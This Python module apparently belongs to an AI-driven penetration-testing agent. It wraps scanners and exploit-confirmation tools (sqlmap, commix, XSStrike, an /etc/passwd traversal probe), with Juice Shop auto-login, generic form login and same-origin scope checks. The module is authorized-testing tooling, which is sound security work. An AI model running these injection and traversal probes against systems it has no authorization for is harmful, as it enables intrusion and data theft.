"""Security-tool wrappers for the authorized-target pentest agent.

Every run is locked to exactly one explicitly-confirmed target (Juice Shop on
localhost, or a real company-owned host confirmed interactively in run_agent).
All URL/host wrappers enforce that single-origin scope. Commands are invoked
without shell=True. The wrappers return dictionaries using a consistent record
schema.
"""
from __future__ import annotations

import hashlib
import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import time
import uuid
from html.parser import HTMLParser
from pathlib import Path
from typing import Any
from urllib.parse import parse_qsl, unquote, urlencode, urljoin, urlsplit, urlunsplit

import requests

PROJECT_DIR = Path(__file__).resolve().parent
XSSTRIKE_SCRIPT = PROJECT_DIR / "XSStrike" / "xsstrike.py"
# Vendored, not installed on PATH: a `commix` binary on PATH was found to be an
# unrelated "Termux Detective" installer-menu script (not commixproject/commix)
# that errors on any real argument and silently produced zero findings forever.
# Confirmed live: `commix --url ... --batch -p x` -> "Error: Type '-h' for Help!"
# Vendoring the real tool here, invoked the same way as XSStrike, fixes this.
COMMIX_SCRIPT = PROJECT_DIR / "Commix" / "commix.py"
# ZAP runs as a separate service. Default to localhost for the CLI/dev case;
# the Docker/API deployment points this at the external ZAP via PENTEST_ZAP_API
# (e.g. http://host.docker.internal:8080 or a compose service name).
ZAP_API = os.getenv("PENTEST_ZAP_API", "http://127.0.0.1:8080").rstrip("/")
# All timeouts are environment-tunable so a slower machine (or a larger target)
# can raise them without editing code. Defaults suit a local Juice Shop run.
REQUEST_TIMEOUT = int(os.getenv("PENTEST_REQUEST_TIMEOUT", "15"))
ZAP_SPIDER_TIMEOUT = int(os.getenv("PENTEST_ZAP_SPIDER_TIMEOUT", "300"))
ZAP_AJAX_SPIDER_TIMEOUT = int(os.getenv("PENTEST_ZAP_AJAX_SPIDER_TIMEOUT", "300"))
ZAP_ACTIVE_SCAN_TIMEOUT = int(os.getenv("PENTEST_ZAP_ACTIVE_SCAN_TIMEOUT", "1800"))
# A dedicated, longer budget for paging ZAP's accumulated alerts at the end of a
# scan: on a big target this can exceed the 15s REQUEST_TIMEOUT, and losing it
# would discard every ZAP finding. Kept separate so it is tuned independently.
ZAP_RESULT_TIMEOUT = int(os.getenv("PENTEST_ZAP_RESULT_TIMEOUT", "120"))


# Per-tool subprocess timeouts (seconds). Each heavy/deep tool gets a budget
# matched to its workload so it finishes instead of being killed mid-scan (the
# cause of run-to-run variance). Every one is overridable via
# PENTEST_TOOL_TIMEOUT_<NAME>, with PENTEST_TOOL_TIMEOUT_DEFAULT as the fallback.
_TOOL_TIMEOUT_DEFAULT = int(os.getenv("PENTEST_TOOL_TIMEOUT_DEFAULT", "600"))


def _tool_timeout(name: str, fallback: int) -> int:
    return int(os.getenv(f"PENTEST_TOOL_TIMEOUT_{name.upper()}", str(fallback)))


TIMEOUT_SUBFINDER   = _tool_timeout("subfinder", 180)
TIMEOUT_AMASS       = _tool_timeout("amass", 600)
TIMEOUT_ASSETFINDER = _tool_timeout("assetfinder", 180)
TIMEOUT_NAABU       = _tool_timeout("naabu", 300)
TIMEOUT_NMAP        = _tool_timeout("nmap", 600)
TIMEOUT_KATANA      = _tool_timeout("katana", 300)
TIMEOUT_HAKRAWLER   = _tool_timeout("hakrawler", 300)
TIMEOUT_ARJUN       = _tool_timeout("arjun", 600)
TIMEOUT_FFUF        = _tool_timeout("ffuf", 600)
TIMEOUT_GOBUSTER    = _tool_timeout("gobuster", 600)
TIMEOUT_NUCLEI      = _tool_timeout("nuclei", 900)
TIMEOUT_NIKTO       = _tool_timeout("nikto", 900)
TIMEOUT_SQLMAP      = _tool_timeout("sqlmap", 900)
TIMEOUT_GHAURI      = _tool_timeout("ghauri", 900)
TIMEOUT_DALFOX      = _tool_timeout("dalfox", 600)
TIMEOUT_XSSTRIKE    = _tool_timeout("xsstrike", 600)
TIMEOUT_COMMIX      = _tool_timeout("commix", 900)
WILDCARD_MATCH_STATUSES = {200, 204, 301, 302, 307, 401, 403}

# Authentication header threaded into every tool call for this run, if the
# operator supplied one (--auth-header) or Juice Shop auto-login succeeded
# (--juiceshop-auto-login). Confirmed live: GET /rest/basket/6 returns 401
# with no header and 200 with real user data with one — an entire class of
# vulnerabilities (anything behind a login) is otherwise completely invisible
# to every tool here, independent of model quality. None by default: nothing
# is ever sent on behalf of the operator unless they explicitly set this.
CURRENT_AUTH_HEADER: str | None = None

# Same literal value as agent.py's _PROBE_VALUE (GET-side blank-value filling),
# kept as its own constant here since this module must not import from agent.py.
_PROBE_VALUE = "ag3ntpr0b3"


def set_auth_header(value: str | None) -> None:
    """Set/clear the Authorization header used by every subsequent tool call."""
    global CURRENT_AUTH_HEADER
    CURRENT_AUTH_HEADER = value or None


def register_and_login_juiceshop(target: str) -> str | None:
    """Register a throwaway account on Juice Shop and log in to get a JWT.

    Juice-Shop-specific (its exact registration/login endpoint paths and field
    names, confirmed live against a running instance) — this is a convenience
    for the default lab target, not a generic auth mechanism for a real site.
    Never raises: auto-login is optional, so on any failure the agent simply
    continues unauthenticated rather than aborting the whole run.
    """
    email = f"agent-{uuid.uuid4().hex[:12]}@example.com"
    password = f"Agent-{uuid.uuid4().hex[:16]}!1"
    base = target.rstrip("/")
    try:
        register_response = requests.post(
            f"{base}/api/Users/",
            json={
                "email": email, "password": password, "passwordRepeat": password,
                "securityQuestion": {"id": 1, "question": "test", "createdAt": "", "updatedAt": ""},
                "securityAnswer": "test",
            },
            timeout=REQUEST_TIMEOUT,
        )
        if register_response.status_code not in (200, 201):
            return None
        login_response = requests.post(
            f"{base}/rest/user/login",
            json={"email": email, "password": password},
            timeout=REQUEST_TIMEOUT,
        )
        login_response.raise_for_status()
        token = login_response.json().get("authentication", {}).get("token")
        return f"Authorization: Bearer {token}" if token else None
    except Exception:
        return None


# Response shapes a JWT can appear under, and hidden-field name hints that carry
# a CSRF/anti-forgery token. Kept generic so one helper serves most real sites'
# login pages (HTML form-POST or JSON-API) without any per-site code.
_JWT_JSON_KEYS = ("token", "access_token", "accessToken", "jwt", "id_token", "idToken")
_CSRF_FIELD_HINTS = ("csrf", "token", "authenticity", "xsrf", "_token")


def _extract_jwt(data: Any) -> str | None:
    """Pull a bearer token out of a decoded JSON login response, if present.

    Checks the common top-level keys plus one level of the usual nesting
    ({"authentication": {"token": ...}}, {"data": {"token": ...}}, ...).
    """
    if isinstance(data, dict):
        for key in _JWT_JSON_KEYS:
            value = data.get(key)
            if isinstance(value, str) and value:
                return value
        for container in ("authentication", "data", "result", "user"):
            nested = data.get(container)
            if isinstance(nested, dict):
                found = _extract_jwt(nested)
                if found:
                    return found
    return None


def form_login(
    target: str,
    login_url: str | None,
    username: str,
    password: str,
    username_field: str | None = None,
    password_field: str | None = None,
) -> str | None:
    """Log into a real site with a username/password and return an auth header line.

    Generic (not Juice-Shop-specific): handles standard HTML form-POST logins and
    JSON-API logins. Returns an "Authorization: Bearer <jwt>" line when the
    response carries a token, else a "Cookie: <session>" line when the login set
    session cookies, else None. Scope-locked to the target origin, so credentials
    are never sent to another host. Never raises and never logs the credentials;
    on anything unexpected it returns None and the run simply continues
    unauthenticated. SSO/OAuth-redirect logins and MFA are out of reach here —
    use an auth token (CURRENT_AUTH_HEADER) for those.
    """
    if not username or not password:
        return None
    base = target.rstrip("/")
    # Resolve the login endpoint. An operator-supplied one must be on the target
    # origin; otherwise find the first same-origin POST form carrying a
    # password-type field (a real login form) and borrow its action + field names.
    if login_url:
        if not is_valid_discovered_url(login_url, target):
            return None
        post_url = login_url
        form_page_url = login_url
    else:
        post_url = None
        form_page_url = base
        try:
            for form in discover_forms(base):
                fields = form.get("fields") or []
                if any("pass" in f.lower() for f in fields):
                    post_url = form["url"]
                    if username_field is None:
                        username_field = next(
                            (f for f in fields if any(h in f.lower() for h in ("user", "email", "login", "name"))),
                            None,
                        )
                    if password_field is None:
                        password_field = next((f for f in fields if "pass" in f.lower()), None)
                    break
        except Exception:
            post_url = None
        if not post_url:
            return None
    user_key = username_field or "username"
    pass_key = password_field or "password"

    session = requests.Session()
    # Fetch the login page first so any CSRF/anti-forgery hidden token and the
    # initial cookies are captured and replayed on the POST.
    hidden: dict[str, str] = {}
    try:
        page = session.get(form_page_url, timeout=REQUEST_TIMEOUT)
        for match in re.finditer(r"<input[^>]*type=[\"']hidden[\"'][^>]*>", page.text, re.IGNORECASE):
            tag = match.group(0)
            name_m = re.search(r"name=[\"']([^\"']+)[\"']", tag, re.IGNORECASE)
            if not name_m or not any(h in name_m.group(1).lower() for h in _CSRF_FIELD_HINTS):
                continue
            value_m = re.search(r"value=[\"']([^\"']*)[\"']", tag, re.IGNORECASE)
            hidden[name_m.group(1)] = value_m.group(1) if value_m else ""
    except Exception:
        pass

    body = {user_key: username, pass_key: password, **hidden}
    # Try a JSON body first (modern APIs), then a classic form-encoded POST.
    for kwargs in ({"json": body}, {"data": body}):
        try:
            resp = session.post(post_url, timeout=REQUEST_TIMEOUT, allow_redirects=True, **kwargs)
        except Exception:
            continue
        if resp.status_code >= 400:
            continue
        try:
            token = _extract_jwt(resp.json())
        except Exception:
            token = None
        if token:
            return f"Authorization: Bearer {token}"
        cookies = session.cookies.get_dict()
        if cookies:
            cookie_line = "; ".join(f"{name}={value}" for name, value in cookies.items())
            return f"Cookie: {cookie_line}"
    return None


# --------------------------------------------------------------------------
# POST-body discovery: real pentest tools only ever tested GET query-string
# parameters, which structurally cannot find anything behind a form submission
# (a login's email/password, a comment box, etc.) — e.g. Juice Shop's classic
# login-bypass SQL injection lives in the POST body of /rest/user/login, never
# in a URL. Two sources, both producing the same {"url", "fields"} shape:
#   1. Generic HTML <form> parsing — works for any real, traditionally
#      server-rendered site (most real company sites still use real forms).
#   2. A small, explicitly Juice-Shop-specific known-endpoint table — Juice
#      Shop's forms are Angular components with no real <form action=...>,
#      so (1) finds nothing there; this mirrors the same pattern already used
#      for register_and_login_juiceshop and is never applied to another host.
# --------------------------------------------------------------------------

class _FormParser(HTMLParser):
    """Extract each <form>'s method/action and its named input/textarea/select fields."""

    def __init__(self) -> None:
        super().__init__()
        self.forms: list[dict[str, Any]] = []
        self._current: dict[str, Any] | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        values = {key: (value or "") for key, value in attrs}
        tag = tag.lower()
        if tag == "form":
            self._current = {"action": values.get("action", ""), "method": values.get("method", "get").lower(), "fields": []}
            self.forms.append(self._current)
        elif tag in ("input", "textarea", "select") and self._current is not None:
            name = values.get("name")
            if name and name not in self._current["fields"]:
                self._current["fields"].append(name)

    def handle_endtag(self, tag: str) -> None:
        if tag.lower() == "form":
            self._current = None


def discover_forms(url: str) -> list[dict[str, Any]]:
    """Find real <form method="post"> elements on one page and their field names.

    Returns same-origin [{"url": <resolved action URL>, "fields": [...]}]
    entries, POST forms only (a GET form is just a query-string URL, already
    covered by the existing param-discovery path) and only forms with at
    least one named field (nothing to test otherwise).
    """
    safe_url = ensure_local_url(url)
    try:
        response = requests.get(safe_url, timeout=REQUEST_TIMEOUT, headers=_auth_header_dict())
        response.raise_for_status()
    except requests.RequestException:
        return []
    parser = _FormParser()
    try:
        parser.feed(response.text)
    except Exception:
        return []
    discovered: list[dict[str, Any]] = []
    seen: set[str] = set()
    for form in parser.forms:
        if form["method"] != "post" or not form["fields"]:
            continue
        action_url = urljoin(safe_url, form["action"] or safe_url)
        if action_url in seen or not is_valid_discovered_url(action_url, safe_url):
            continue
        seen.add(action_url)
        discovered.append({"url": action_url, "fields": list(form["fields"])})
    return discovered


# Explicitly Juice-Shop-specific (its exact REST paths and JSON field names,
# confirmed live against a running instance — the login/register pair was
# already proven working in register_and_login_juiceshop). Never applied to
# any other target; build_action_options only offers these for a loopback host.
JUICESHOP_KNOWN_POST_ENDPOINTS: tuple[dict[str, Any], ...] = (
    {"path": "/rest/user/login", "fields": ["email", "password"]},
    {"path": "/api/Users/", "fields": ["email", "password", "passwordRepeat", "securityAnswer"]},
    {"path": "/api/Feedbacks/", "fields": ["comment", "rating"]},
)


def discover_known_post_endpoints_juiceshop(target: str) -> list[dict[str, Any]]:
    base = target.rstrip("/")
    return [{"url": f"{base}{entry['path']}", "fields": list(entry["fields"])} for entry in JUICESHOP_KNOWN_POST_ENDPOINTS]


def build_json_body(fields: list[str]) -> str:
    """A valid JSON POST body with every discovered field set to a safe,
    non-empty placeholder (same rationale as _fill_blank_query_values for GET:
    a blank/missing value degrades these tools' own detection heuristics).
    The exploit tool is told which single field to attack via its own -p flag;
    every other field just needs a realistic, present value.
    """
    return json.dumps({field: _PROBE_VALUE for field in fields}, separators=(",", ":"))


def _auth_header_dict() -> dict[str, str]:
    """Parse CURRENT_AUTH_HEADER ("Key: Value") into a requests-style dict."""
    if not CURRENT_AUTH_HEADER or ":" not in CURRENT_AUTH_HEADER:
        return {}
    key, _, value = CURRENT_AUTH_HEADER.partition(":")
    return {key.strip(): value.strip()}


def _combined_headers_arg(*extra: str | None) -> str | None:
    """Join CURRENT_AUTH_HEADER with any extra "Key: Value" header line(s) into
    one newline-separated string, the format every sqlmap-family tool here
    accepts for --headers/--header (sqlmap/ghauri/commix/xsstrike all confirmed
    against their own --help/source). Returns None if nothing applies.
    """
    lines = [line for line in (CURRENT_AUTH_HEADER, *extra) if line]
    return "\n".join(lines) if lines else None

# All 17 wrappers are registered. Some are intentionally excluded from the
# localhost profile (e.g. subdomain enumeration has no meaningful localhost use).
TOOL_CATEGORIES: dict[str, dict[str, Any]] = {
    "recon": {
        "description": "Discover subdomains and external attack-surface assets for an authorized domain.",
        "tools": ["subfinder", "amass", "assetfinder"],
    },
    "port_scan": {
        "description": "Identify open ports and services on the authorized target host.",
        "tools": ["naabu", "nmap"],
    },
    "crawl": {
        "description": "Discover application pages, routes, forms, and endpoints.",
        "tools": ["katana", "hakrawler"],
    },
    "param_discovery": {
        "description": "Find hidden HTTP query parameters on a discovered endpoint so injection tools have an input to test.",
        "tools": ["arjun"],
    },
    "directory_discovery": {
        "description": "Discover common web paths and files using a local wordlist.",
        "tools": ["ffuf", "gobuster"],
    },
    "vuln_scan": {
        "description": "Identify known web-application vulnerabilities and configuration issues.",
        "tools": ["nuclei", "nikto"],
    },
    "deep_scan": {
        "description": "Crawl and actively scan the application through the running OWASP ZAP API.",
        "tools": ["zap"],
    },
    "exploit_confirm_sqli": {
        "description": "Test a discovered parameterized local URL for SQL injection; do not invent parameters.",
        "tools": ["sqlmap", "ghauri"],
    },
    "exploit_confirm_xss": {
        "description": "Test a discovered parameterized local URL for cross-site scripting.",
        "tools": ["dalfox", "xsstrike"],
    },
    "exploit_confirm_cmdi": {
        "description": "Test a discovered parameterized local URL for command injection.",
        "tools": ["commix"],
    },
    "exploit_confirm_lfi": {
        "description": "Test a discovered parameterized local URL for local file inclusion / path traversal.",
        "tools": ["lfi"],
    },
    "exploit_confirm_ssti": {
        "description": "Test a discovered parameterized local URL for server-side template injection.",
        "tools": ["ssti"],
    },
}

# Explicit argument contracts. Qwen may select only arguments generated from
# discovered local endpoints; this schema is checked again immediately before
# execution, independently of the action-option builder.
TOOL_ARGUMENT_SCHEMAS: dict[str, dict[str, Any]] = {
    "subfinder": {"required": ["domain"], "optional": []},
    "amass": {"required": ["domain"], "optional": []},
    "assetfinder": {"required": ["domain"], "optional": []},
    "naabu": {"required": ["hosts"], "optional": []},
    "nmap": {"required": ["host"], "optional": []},
    "katana": {"required": ["url"], "optional": []},
    "hakrawler": {"required": ["url"], "optional": []},
    "arjun": {"required": ["url"], "optional": []},
    "ffuf": {"required": ["url", "wordlist"], "optional": []},
    "gobuster": {"required": ["url", "wordlist"], "optional": []},
    "nuclei": {"required": ["url"], "optional": []},
    "nikto": {"required": ["url"], "optional": []},
    "zap": {"required": ["url"], "optional": []},
    "sqlmap": {"required": ["url", "param"], "optional": ["data"]},
    "ghauri": {"required": ["url", "param"], "optional": ["data"]},
    "dalfox": {"required": ["url"], "optional": ["data"]},
    "xsstrike": {"required": ["url"], "optional": ["data"]},
    "commix": {"required": ["url", "param"], "optional": ["data"]},
    "lfi": {"required": ["url", "param"], "optional": []},
    "ssti": {"required": ["url", "param"], "optional": []},
}

TOOL_DESCRIPTIONS: dict[str, str] = {
    "subfinder": "Passive subdomain discovery (disabled for localhost).",
    "amass": "Passive attack-surface/subdomain discovery (disabled for localhost).",
    "assetfinder": "Subdomain discovery (disabled for localhost).",
    "naabu": "Find open TCP ports on the target loopback host.",
    "nmap": "Identify services on the target loopback host/port.",
    "katana": "Crawl same-origin pages and extract reachable URLs.",
    "hakrawler": "Crawl links from the local web application.",
    "arjun": "Brute-force hidden HTTP query parameters on a discovered endpoint; emits parameterized URLs the SQLi/XSS/CMDi tools can then test.",
    "ffuf": "Discover common paths using the approved local wordlist.",
    "gobuster": "Discover common directories using the approved local wordlist.",
    "nuclei": "Match the local application against installed vulnerability templates.",
    "nikto": "Check the local web server for common configuration and server issues.",
    "zap": "Spider and actively scan the exact local target context through ZAP API.",
    "sqlmap": "Test an observed HTTP query parameter for SQL injection.",
    "ghauri": "Independently test an observed HTTP query parameter for SQL injection.",
    "dalfox": "Test an observed query-string URL for XSS candidates.",
    "xsstrike": "Test an observed query-string URL for XSS candidates.",
    "commix": "Test an observed HTTP query parameter for command injection.",
    "lfi": "Test an observed HTTP query parameter for local file inclusion / path traversal (confirms on /etc/passwd content).",
    "ssti": "Test an observed HTTP query parameter for server-side template injection (confirms on server-side expression evaluation).",
}


def _record(
    tool: str,
    *,
    kind: str = "finding",
    name: str,
    severity: str | None = None,
    confidence: str | None = None,
    url: str | None = None,
    method: str | None = None,
    parameter: str | None = None,
    evidence: str | None = None,
    root_cause: str | None = None,
    remediation: str | None = None,
    reference: Any = None,
    cvss_vector: str | None = None,
    cvss_score: float | None = None,
    verified: bool = False,
    raw_output: str | None = None,
) -> dict[str, Any]:
    """Create the common record shape used by every tool wrapper."""
    return {
        "kind": kind,
        "tool": tool,
        "name": name,
        "severity": severity or "Unclassified",
        "confidence": confidence or "Not supplied",
        "verified": bool(verified),
        "url": url,
        "method": method,
        "parameter": parameter,
        "evidence": evidence,
        "root_cause": root_cause,
        "remediation": remediation,
        "reference": reference,
        "cvss_vector": cvss_vector,
        "cvss_score": cvss_score,
        "dread_score": None,
        "raw_output": raw_output,
    }


def ensure_local_url(url: str) -> str:
    """Validate a URL is well-formed HTTP(S) with no credentials/control chars.

    This no longer restricts the HOST itself to loopback: the project now
    supports one explicitly-authorized target per run (localhost or a real,
    company-owned host), confirmed interactively in run_agent(). The actual
    scope lock is same-origin enforcement against that confirmed target,
    applied everywhere a URL is used (is_valid_discovered_url,
    validate_tool_arguments) — never an open allow-list of arbitrary hosts.
    """
    if not isinstance(url, str) or not url or "\\" in url or any(ord(ch) < 0x20 for ch in url):
        raise ValueError(f"Invalid URL: {url!r}")
    parsed = urlsplit(url)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        raise ValueError(f"Invalid URL: {url!r}")
    if parsed.username or parsed.password:
        raise ValueError("Credentials are not allowed inside target URLs.")
    # Reject stack-trace/source-location pseudo-URLs that some scanner output
    # places after JavaScript filenames (for example /app.js:280:10).
    if re.search(r":\d+:\d+$", parsed.path):
        raise ValueError(f"Invalid source-location value, not an HTTP route: {url!r}")
    return url


def is_valid_discovered_url(url: Any, target: str) -> bool:
    """Return True only for a well-formed HTTP URL on the exact target origin."""
    if not isinstance(url, str):
        return False
    candidate = url.strip()
    if not candidate or candidate != url or "\\" in candidate:
        return False
    if any(ch.isspace() or ord(ch) < 0x20 for ch in candidate):
        return False
    try:
        target_parts = urlsplit(ensure_local_url(target))
        safe = ensure_local_url(candidate)
        candidate_parts = urlsplit(safe)
        if re.search(r":\d+:\d+$", candidate_parts.path):
            return False
        # Reject client-side template placeholders (Handlebars/Angular/Mustache
        # style, e.g. "{{href}}") that crawlers sometimes extract verbatim out
        # of a JS string literal. These are never real server routes — confirmed
        # live: ZAP's active-scan API outright rejected one with a 400 error,
        # and the exact pattern ({{href}}, {{blueSky}}, {{reddit}}, etc.) has
        # recurred across multiple runs against this same application.
        decoded_path = unquote(candidate_parts.path)
        if "{{" in decoded_path and "}}" in decoded_path:
            return False
        return (
            candidate_parts.scheme,
            candidate_parts.hostname,
            candidate_parts.port,
        ) == (
            target_parts.scheme,
            target_parts.hostname,
            target_parts.port,
        )
    except (TypeError, ValueError):
        return False


def ensure_local_host(host: str) -> str:
    """Normalize a bare host for nmap/naabu. Scope is enforced by comparing this
    against the confirmed target's hostname in validate_tool_arguments, not by
    an allow-list here (see ensure_local_url for why)."""
    candidate = host.strip().strip("[]").lower()
    if not candidate or any(ch.isspace() or ord(ch) < 0x20 for ch in candidate):
        raise ValueError(f"Invalid host: {host!r}")
    return candidate


def validate_tool_arguments(tool: str, arguments: dict[str, Any], target: str) -> dict[str, Any]:
    """Validate exact wrapper arguments against schemas and the local target.

    The agent deliberately cannot pass arbitrary shell flags or arbitrary file
    paths. URL/parameter values must come from the discovered local endpoint set.
    """
    schema = TOOL_ARGUMENT_SCHEMAS.get(tool)
    if schema is None:
        raise ValueError(f"No argument schema registered for tool: {tool}")
    required = set(schema["required"])
    optional = set(schema.get("optional", []))
    supplied = set(arguments)
    if not required.issubset(supplied) or not supplied.issubset(required | optional):
        missing = sorted(required - supplied)
        extra = sorted(supplied - required - optional)
        raise ValueError(f"Invalid arguments for {tool}; missing={missing}, unexpected={extra}")

    target_parts = urlsplit(ensure_local_url(target))
    if "url" in arguments:
        safe_url = ensure_local_url(str(arguments["url"]))
        parts = urlsplit(safe_url)
        if (parts.scheme, parts.hostname, parts.port) != (target_parts.scheme, target_parts.hostname, target_parts.port):
            raise ValueError(f"URL is not on the original target origin: {safe_url}")
    if "host" in arguments:
        host = ensure_local_host(str(arguments["host"]))
        if host != target_parts.hostname:
            raise ValueError("Nmap host must be the original target host.")
    if "hosts" in arguments:
        hosts = arguments["hosts"]
        if not isinstance(hosts, list) or not hosts:
            raise ValueError("Naabu hosts must be a non-empty list.")
        safe_hosts = [ensure_local_host(str(host)) for host in hosts]
        if any(host != target_parts.hostname for host in safe_hosts):
            raise ValueError("Naabu hosts must contain only the original target host.")
    if "domain" in arguments:
        domain = ensure_local_host(str(arguments["domain"]))
        if domain != target_parts.hostname:
            raise ValueError("Subdomain reconnaissance's domain must be the original target host.")
    if "data" in arguments:
        data_value = arguments["data"]
        if not isinstance(data_value, str) or not data_value.strip():
            raise ValueError(f"{tool} POST data must be a non-empty string.")
        if len(data_value) > 10_000:
            raise ValueError(f"{tool} POST data is implausibly large; refusing.")
        try:
            parsed_body = json.loads(data_value)
        except json.JSONDecodeError as exc:
            raise ValueError(f"{tool} POST data must be valid JSON (this project only builds JSON bodies): {exc}")
        if not isinstance(parsed_body, dict):
            raise ValueError(f"{tool} POST data must be a JSON object.")
    if "param" in arguments:
        param = arguments["param"]
        if not isinstance(param, str) or not param.strip():
            raise ValueError(f"{tool} requires a non-empty parameter name.")
        if "data" in arguments:
            # POST-body test: the field under test must actually be a key in
            # the JSON body being sent, not a URL query parameter.
            body_fields = json.loads(arguments["data"]) if isinstance(arguments["data"], str) else {}
            if param not in body_fields:
                raise ValueError(f"Parameter {param!r} was not observed in the POST body.")
        else:
            from urllib.parse import parse_qs
            query_params = parse_qs(urlsplit(str(arguments["url"])).query, keep_blank_values=True)
            if param not in query_params:
                raise ValueError(f"Parameter {param!r} was not observed in the URL query string.")
    if tool in {"dalfox", "xsstrike"} and "data" not in arguments:
        from urllib.parse import parse_qs
        if not parse_qs(urlsplit(str(arguments["url"])).query, keep_blank_values=True):
            raise ValueError(f"{tool} requires a discovered URL with an HTTP query parameter (or a POST data payload).")
    if "wordlist" in arguments:
        selected = Path(str(arguments["wordlist"])).expanduser().resolve()
        approved = Path(resolve_wordlist()).resolve()
        if selected != approved or not selected.is_file():
            raise ValueError("Wordlist must be the configured local project/SecLists wordlist.")
    return arguments


def _run(cmd: list[str], *, input_data: str | None = None, timeout: int = 180, cwd: Path | None = None) -> subprocess.CompletedProcess[str]:
    """Execute a tool safely, capture both streams, and enforce a timeout."""
    executable = shutil.which(cmd[0]) if cmd else None
    if not executable:
        raise FileNotFoundError(f"Required executable not found on PATH: {cmd[0] if cmd else '(empty command)'}")
    cmd = [executable, *cmd[1:]]
    return subprocess.run(
        cmd,
        input=input_data,
        capture_output=True,
        text=True,
        timeout=timeout,
        cwd=str(cwd) if cwd else None,
        check=False,
    )



def _positive_detection(output: str, positive_markers: tuple[str, ...], negative_markers: tuple[str, ...] = ("not vulnerable", "not injectable", "no injection point", "no vulnerabilities found", "not susceptible", "does not seem to be injectable", "do not appear to be injectable")) -> bool:
    """Detect a real positive confirmation without one negative line elsewhere
    in a long, multi-technique scan suppressing it.

    sqlmap/ghauri test several techniques per parameter and print a negative
    line for each one that fails before (if ever) printing the real positive
    confirmation for the technique that works. The previous version of this
    function checked negative markers against the ENTIRE output and returned
    False if any matched anywhere — so a single negative line (the normal
    case even on a genuinely vulnerable parameter) could silently suppress a
    real positive confirmation found later in the same output. Checking
    line-by-line, and only letting a negative marker suppress a match on ITS
    OWN line, fixes this without weakening the original purpose: a positive
    marker substring appearing inside a negated sentence on the same line
    (e.g. "...does not seem to be injectable") still correctly does not count.
    """
    for line in output.lower().splitlines():
        if any(marker in line for marker in negative_markers):
            continue
        if any(marker in line for marker in positive_markers):
            return True
    return False


def _check_process(tool: str, proc: subprocess.CompletedProcess[str]) -> None:
    if proc.returncode != 0 and not (proc.stdout or "").strip():
        error = (proc.stderr or proc.stdout or "No diagnostic output").strip()
        raise RuntimeError(f"{tool} exited with status {proc.returncode}: {error[-1500:]}")


def resolve_wordlist() -> str:
    candidates = [
        PROJECT_DIR / "wordlists" / "quick-web.txt",
        Path.home() / "SecLists" / "Discovery" / "Web-Content" / "common.txt",
        Path("/opt/homebrew/share/seclists/Discovery/Web-Content/common.txt"),
        Path("/usr/share/seclists/Discovery/Web-Content/common.txt"),
        Path("/usr/share/wordlists/dirb/common.txt"),
    ]
    for candidate in candidates:
        if candidate.is_file():
            return str(candidate)
    raise FileNotFoundError("No web wordlist found. Expected the project's wordlists/quick-web.txt or a SecLists/dirb wordlist.")


def tool_availability() -> dict[str, tuple[bool, str]]:
    """Check installed binaries and service dependencies without executing scans."""
    binary_for = {
        "subfinder": "subfinder", "amass": "amass", "assetfinder": "assetfinder",
        "naabu": "naabu", "nmap": "nmap", "katana": "katana", "hakrawler": "hakrawler",
        "arjun": "arjun",
        "ffuf": "ffuf", "gobuster": "gobuster", "nuclei": "nuclei", "nikto": "nikto",
        "sqlmap": "sqlmap", "ghauri": "ghauri", "dalfox": "dalfox",
    }
    status: dict[str, tuple[bool, str]] = {}
    for name, binary in binary_for.items():
        found = shutil.which(binary)
        status[name] = (bool(found), found or f"'{binary}' not found on PATH")

    # Vendored like XSStrike, not resolved via PATH: a `commix` binary on PATH
    # was found to be an unrelated installer-menu script, not the real tool.
    if COMMIX_SCRIPT.is_file():
        status["commix"] = (True, str(COMMIX_SCRIPT))
    else:
        status["commix"] = (False, f"Commix script not found: {COMMIX_SCRIPT}")

    # Built-in probes implemented in pure Python (requests only, no external
    # binary), so they are always available wherever the API itself runs.
    status["lfi"] = (True, "built-in (requests-based /etc/passwd traversal probe)")
    status["ssti"] = (True, "built-in (requests-based template-evaluation probe)")

    try:
        import requests as _requests  # noqa: F401
        if not XSSTRIKE_SCRIPT.is_file():
            status["xsstrike"] = (False, f"XSStrike script not found: {XSSTRIKE_SCRIPT}")
        elif importlib.util.find_spec("tld") is None or importlib.util.find_spec("fuzzywuzzy") is None:
            status["xsstrike"] = (False, "XSStrike dependencies missing; install XSStrike/requirements.txt in the venv")
        else:
            status["xsstrike"] = (True, str(XSSTRIKE_SCRIPT))
    except Exception as exc:
        status["xsstrike"] = (False, str(exc))

    try:
        response = requests.get(f"{ZAP_API}/JSON/core/view/version/", timeout=REQUEST_TIMEOUT)
        response.raise_for_status()
        version = response.json().get("version", "unknown")
        status["zap"] = (True, f"ZAP API {version} at {ZAP_API}")
    except Exception as exc:
        status["zap"] = (False, f"ZAP API unavailable at {ZAP_API}: {exc}")

    try:
        resolve_wordlist()
        wordlist_ok = True
        wordlist_msg = "wordlist available"
    except FileNotFoundError as exc:
        wordlist_ok = False
        wordlist_msg = str(exc)
    for name in ("ffuf", "gobuster"):
        available, detail = status[name]
        status[name] = (available and wordlist_ok, detail if wordlist_ok else wordlist_msg)
    return status


# ---------------------------- Reconnaissance ----------------------------

def run_subfinder(domain: str) -> list[dict[str, Any]]:
    if domain.lower() in {"localhost", "127.0.0.1", "::1"}:
        raise ValueError("Subdomain enumeration is not meaningful for a localhost target.")
    proc = _run(["subfinder", "-d", domain, "-silent"], timeout=TIMEOUT_SUBFINDER)
    _check_process("subfinder", proc)
    return [_record("subfinder", kind="observation", name="Discovered subdomain", url=f"https://{line.strip()}", evidence=line.strip()) for line in proc.stdout.splitlines() if line.strip()]


def run_amass(domain: str) -> list[dict[str, Any]]:
    if domain.lower() in {"localhost", "127.0.0.1", "::1"}:
        raise ValueError("Subdomain enumeration is not meaningful for a localhost target.")
    proc = _run(["amass", "enum", "-passive", "-d", domain], timeout=TIMEOUT_AMASS)
    _check_process("amass", proc)
    return [_record("amass", kind="observation", name="Discovered subdomain", url=f"https://{line.strip()}", evidence=line.strip()) for line in proc.stdout.splitlines() if line.strip()]


def run_assetfinder(domain: str) -> list[dict[str, Any]]:
    if domain.lower() in {"localhost", "127.0.0.1", "::1"}:
        raise ValueError("Subdomain enumeration is not meaningful for a localhost target.")
    proc = _run(["assetfinder", "--subs-only", domain], timeout=TIMEOUT_ASSETFINDER)
    _check_process("assetfinder", proc)
    return [_record("assetfinder", kind="observation", name="Discovered subdomain", url=f"https://{line.strip()}", evidence=line.strip()) for line in proc.stdout.splitlines() if line.strip()]


